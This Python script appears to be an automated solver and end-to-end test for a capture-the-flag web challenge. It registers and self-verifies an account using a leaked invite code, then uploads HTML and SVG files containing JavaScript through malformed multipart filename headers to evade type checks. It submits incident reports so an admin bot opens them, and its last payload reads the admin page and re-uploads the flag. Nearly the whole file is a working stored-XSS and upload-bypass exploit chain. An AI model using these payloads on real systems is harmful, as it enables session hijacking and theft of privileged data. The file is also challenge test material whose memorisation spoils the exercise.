#!/usr/bin/env python3
import json
import os
import time
import uuid
from pathlib import Path

import requests

BASE = os.environ.get("TARGET_URL", "http://blackout-ops-target:1337").rstrip("/")
session = requests.Session()
EXPECTED_FLAG = json.loads(Path("/opt/test/manifest.json").read_text(encoding="utf-8"))["flag"]

def gql(query, variables=None):
    response = session.post(
        BASE + "/graphql",
        json={"query": query, "variables": variables or {}},
        timeout=15
    )
    response.raise_for_status()
    result = response.json()
    assert "errors" not in result, result.get("errors")
    return result["data"]

email = "html-bot-" + uuid.uuid4().hex[:8] + "@blackout.ttp"
password = "Blackout-Ops-2026"

user = gql(
    "mutation($email:String!,$password:String!){register(email:$email,password:$password){id email inviteCode verified}}",
    {"email": email, "password": password}
)["register"]
assert user["verified"] is False

lookup = gql(
    "query($email:String!){user(email:$email){id email inviteCode verified}}",
    {"email": email}
)["user"]
assert lookup["inviteCode"] == user["inviteCode"]

login = gql(
    "mutation($email:String!,$password:String!){login(email:$email,password:$password){id verified}}",
    {"email": email, "password": password}
)["login"]
assert login["verified"] is False

verified = gql(
    "mutation($code:String!){verifyAccount(inviteCode:$code){id verified}}",
    {"code": user["inviteCode"]}
)["verifyAccount"]
assert verified["verified"] is True

html_name = "review-" + uuid.uuid4().hex[:10] + ".html"
proof_name = "html-bot-" + uuid.uuid4().hex[:10] + ".jpg"
html = f"""<!doctype html><html><body><script>
const form = new FormData();
form.append('file', new Blob(['BLACKOUT_HTML_BOT_CANARY'], {{type:'image/jpeg'}}), '{proof_name}');
fetch('/upload', {{method:'POST', body:form}}).then(() => {{
  setTimeout(() => {{ location.href = '/dashboard'; }}, 250);
}});
</script></body></html>""".encode()

boundary = "----BlackoutHtml" + uuid.uuid4().hex
multipart = (
    f"--{boundary}\r\n"
    f'Content-Disposition: form-data; name="file"; a="hoge.png"; "filename="/{html_name}\r\n'
    "Content-Type: image/png\r\n\r\n"
).encode() + html + f"\r\n--{boundary}--\r\n".encode()

uploaded = session.post(
    BASE + "/upload",
    data=multipart,
    headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    timeout=15
)
assert uploaded.status_code == 200, (uploaded.status_code, uploaded.text)

public_html = session.get(BASE + "/files/" + html_name, timeout=10)
assert public_html.status_code == 200
assert public_html.headers.get("Content-Type", "").startswith("text/html")

report = gql(
    "mutation($title:String!,$details:String!,$url:String){submitIncidentReport(title:$title,details:$details,evidenceUrl:$url){id status}}",
    {
        "title": "HTML evidence browser smoke",
        "details": "Please inspect the uploaded HTML evidence.",
        "url": "http://127.0.0.1:1337/files/" + html_name
    }
)["submitIncidentReport"]
assert report["status"] == "PENDING"

deadline = time.time() + 60
html_passed = False
while time.time() < deadline:
    response = requests.get(BASE + "/files/" + proof_name, timeout=10)
    if response.status_code == 200:
        assert response.text == "BLACKOUT_HTML_BOT_CANARY", response.text
        html_passed = True
        break
    time.sleep(1)
if not html_passed:
    raise SystemExit("Admin bot did not execute the uploaded HTML evidence")
print("BLACKOUT OPS LAC HTML -> ADMIN BOT SMOKE PASS")

svg_name = "evidence-" + uuid.uuid4().hex[:10] + ".svg"
svg_proof_name = "svg-bot-" + uuid.uuid4().hex[:10] + ".jpg"
svg = f"""<svg xmlns="http://www.w3.org/2000/svg"><script><![CDATA[
const form = new FormData();
form.append('file', new Blob(['BLACKOUT_SVG_BOT_CANARY'], {{type:'image/jpeg'}}), '{svg_proof_name}');
fetch('/upload', {{method:'POST', body:form}}).then(() => {{
  setTimeout(() => {{ location.href = '/dashboard'; }}, 250);
}});
]]></script></svg>""".encode()

svg_boundary = "----BlackoutSvg" + uuid.uuid4().hex
svg_multipart = (
    f"--{svg_boundary}\r\n"
    f"Content-Disposition: form-data; name=\"file\"; filename=\"evidence.png\"; filename*=UTF-8''{svg_name}\r\n"
    "Content-Type: image/svg+xml\r\n\r\n"
).encode() + svg + f"\r\n--{svg_boundary}--\r\n".encode()
svg_uploaded = session.post(
    BASE + "/upload",
    data=svg_multipart,
    headers={"Content-Type": f"multipart/form-data; boundary={svg_boundary}"},
    timeout=15
)
assert svg_uploaded.status_code == 200, (svg_uploaded.status_code, svg_uploaded.text)
svg_response = session.get(BASE + "/files/" + svg_name, timeout=10)
assert svg_response.status_code == 200
assert svg_response.headers.get("Content-Type", "").startswith("image/svg+xml")

svg_report = gql(
    "mutation($title:String!,$details:String!,$url:String){submitIncidentReport(title:$title,details:$details,evidenceUrl:$url){id status}}",
    {
        "title": "SVG evidence browser smoke",
        "details": "Please inspect the uploaded SVG evidence.",
        "url": "http://127.0.0.1:1337/files/" + svg_name
    }
)["submitIncidentReport"]
assert svg_report["status"] == "PENDING"

deadline = time.time() + 60
svg_passed = False
while time.time() < deadline:
    response = requests.get(BASE + "/files/" + svg_proof_name, timeout=10)
    if response.status_code == 200:
        assert response.text == "BLACKOUT_SVG_BOT_CANARY", response.text
        svg_passed = True
        break
    time.sleep(1)
if not svg_passed:
    raise SystemExit("Admin bot did not execute the uploaded SVG evidence")


print("BLACKOUT OPS FILENAME-STAR SVG -> ADMIN BOT SMOKE PASS")

flag_svg_name = "flag-evidence-" + uuid.uuid4().hex[:10] + ".svg"
flag_file_name = "svg-web-flag-" + uuid.uuid4().hex[:10] + ".jpg"
flag_svg = f"""<svg xmlns="http://www.w3.org/2000/svg"><script><![CDATA[
fetch('/admin').then(response => response.text()).then(markup => {{
  const page = new DOMParser().parseFromString(markup, 'text/html');
  const flag = page.querySelector('h4').textContent.trim();
  const form = new FormData();
  form.append('file', new Blob([flag], {{type:'image/jpeg'}}), '{flag_file_name}');
  return fetch('/upload', {{method:'POST', body:form}});
}}).then(() => {{
  setTimeout(() => {{ location.href = '/dashboard'; }}, 250);
}});
]]></script></svg>""".encode()

flag_boundary = "----BlackoutSvgFlag" + uuid.uuid4().hex
flag_multipart = (
    f"--{flag_boundary}\r\n"
    f"Content-Disposition: form-data; name=\"file\"; filename=\"evidence.png\"; filename*=UTF-8''{flag_svg_name}\r\n"
    "Content-Type: image/svg+xml\r\n\r\n"
).encode() + flag_svg + f"\r\n--{flag_boundary}--\r\n".encode()
flag_upload = session.post(
    BASE + "/upload",
    data=flag_multipart,
    headers={"Content-Type": f"multipart/form-data; boundary={flag_boundary}"},
    timeout=15
)
assert flag_upload.status_code == 200, (flag_upload.status_code, flag_upload.text)

flag_report = gql(
    "mutation($title:String!,$details:String!,$url:String){submitIncidentReport(title:$title,details:$details,evidenceUrl:$url){id status}}",
    {
        "title": "SVG protected-page review",
        "details": "Please review this SVG evidence.",
        "url": "http://127.0.0.1:1337/files/" + flag_svg_name
    }
)["submitIncidentReport"]
assert flag_report["status"] == "PENDING"

deadline = time.time() + 60
flag_passed = False
while time.time() < deadline:
    response = requests.get(BASE + "/files/" + flag_file_name, timeout=10)
    if response.status_code == 200:
        retrieved = response.text.strip()
        assert retrieved == EXPECTED_FLAG, {
            "expected": EXPECTED_FLAG,
            "retrieved": retrieved
        }
        flag_passed = True
        break
    time.sleep(1)
if not flag_passed:
    raise SystemExit("Admin bot did not publish the Flag from the filename-star SVG path")

print("BLACKOUT OPS OFFICIAL SVG -> ADMIN BOT -> EXACT WEB FLAG E2E PASS")
